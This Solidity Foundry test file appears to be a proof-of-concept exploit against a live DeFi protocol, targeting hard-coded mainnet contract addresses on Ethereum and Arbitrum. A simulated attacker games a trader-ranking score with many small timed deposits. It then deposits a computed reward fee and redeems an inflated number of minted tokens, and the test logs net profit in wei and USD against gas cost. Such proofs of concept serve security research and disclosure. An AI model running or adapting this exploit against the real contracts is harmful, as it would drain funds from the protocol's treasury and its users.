// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";
interface IERC20X { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns(bool); }
interface IM { function totalRankSum() external view returns(uint256); function getRankingList() external view returns(address[] memory); function getTraderScore(address) external view returns(uint256); function getNPoints() external view returns(uint256); }
interface IT is IERC20X { function depositRewardFee() external payable; function redeem(uint256) external returns(uint256); function totalSupply() external view returns(uint256); }
interface IF { function createProPortfolio() external; function getUserPortfolioAddress(address) external view returns(address); }
interface IV is IERC20X { function deposit(uint256,address) external returns(uint256); function rankMe() external; function owner() external view returns(address); }
contract LiveCrossTest is Test {
  receive() external payable {}
  function _run(string memory tag, address FACT, address MGR, address TR, address USDC, uint256 GAS_PRICE, uint256 ETH_USD) internal {
    (address best,uint256 bestScore,uint256 sum,uint256 T,address[] memory rl)=_best(MGR);
    uint256 bal=address(TR).balance;
    emit log_string(tag);
    emit log_named_uint("block", block.number);
    emit log_named_uint("totalRankSum", T);
    emit log_named_uint("sumScores", sum);
    emit log_named_uint("rlLen", rl.length);
    emit log_named_address("best", best);
    emit log_named_uint("bestScore", bestScore);
    emit log_named_uint("treasuryBalWei", bal);
    emit log_named_uint("treasuryBalUsd1e8", bal*ETH_USD/1e18);
    // fresh attacker
    address attacker=address(0xBEEF2424);
    deal(USDC,attacker,10e6);
    uint256 g0=gasleft();
    vm.startPrank(attacker);
    IF(FACT).createProPortfolio();
    address v=IF(FACT).getUserPortfolioAddress(attacker);
    IERC20X(USDC).approve(v,type(uint256).max);
    IV(v).deposit(1e6,attacker);
    uint256 n=IM(MGR).getNPoints();
    for(uint i=1;i<n;i++){ vm.warp(block.timestamp+10); IV(v).deposit(100,attacker); }
    IV(v).rankMe();
    vm.stopPrank();
    uint256 gSetup=g0-gasleft();
    uint256 score=IM(MGR).getTraderScore(attacker);
    emit log_named_uint("freshScore", score);
    emit log_named_uint("gasSetup", gSetup);
    // use actual treasury balance snapshot before extraction (could include dep fee)
    bal=address(TR).balance;
    uint256 X=bal*T/score;
    vm.deal(attacker,X);
    uint256 beforeEth=attacker.balance;
    uint256 beforeW=IT(TR).balanceOf(attacker);
    uint256 g1=gasleft();
    vm.startPrank(attacker);
    IT(TR).depositRewardFee{value:X}();
    uint256 minted=IT(TR).balanceOf(attacker)-beforeW;
    IT(TR).redeem(minted);
    vm.stopPrank();
    uint256 gExec=g1-gasleft();
    uint256 gross=attacker.balance-beforeEth;
    uint256 gasCost=(gSetup+gExec)*GAS_PRICE;
    emit log_named_uint("X",X);
    emit log_named_uint("minted",minted);
    emit log_named_uint("grossWei",gross);
    emit log_named_uint("grossUsd1e8",gross*ETH_USD/1e18);
    emit log_named_uint("gasExec",gExec);
    emit log_named_uint("gasCostWei",gasCost);
    emit log_named_uint("gasCostUsd1e8",gasCost*ETH_USD/1e18);
    if(gross>=gasCost){
      emit log_named_uint("netPositiveWei",gross-gasCost);
      emit log_named_uint("netPositiveUsd1e8",(gross-gasCost)*ETH_USD/1e18);
    } else {
      emit log_named_uint("netNegativeWei",gasCost-gross);
      emit log_named_uint("netNegativeUsd1e8",(gasCost-gross)*ETH_USD/1e18);
    }
    require(minted>X,"overmint");
  }
  function _best(address MGR) internal view returns(address best,uint256 bestScore,uint256 sum,uint256 T,address[] memory rl){
    T=IM(MGR).totalRankSum(); rl=IM(MGR).getRankingList();
    for(uint i;i<rl.length;i++){uint s=IM(MGR).getTraderScore(rl[i]); sum+=s; if(s>bestScore){bestScore=s;best=rl[i];}}
  }
  function test_eth() public { _run("ETHEREUM",0xc62C7b84330E11A77DF465FEB9755aFB764451FA,0xBD06b9c9dFb8b888631d5C23c02Cc931e7B231E9,0x9CD8D94f69Ed3cA784231E162905745c436d22Bc,0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48,61120054,147892807070); }
  function test_arb() public { _run("ARBITRUM",0xd6C2D4081d14641ebdD225f73f3480e2507887F1,0x91C796Ae40De4c0401f291d1aF19b0627e5681E2,0x5F2D9c9619807182a9C3353FF67fd695b6d1b892,0xaf88d065e77c8cC2239327C5EDb3A432268e5831,20014000,147892807070); }
}
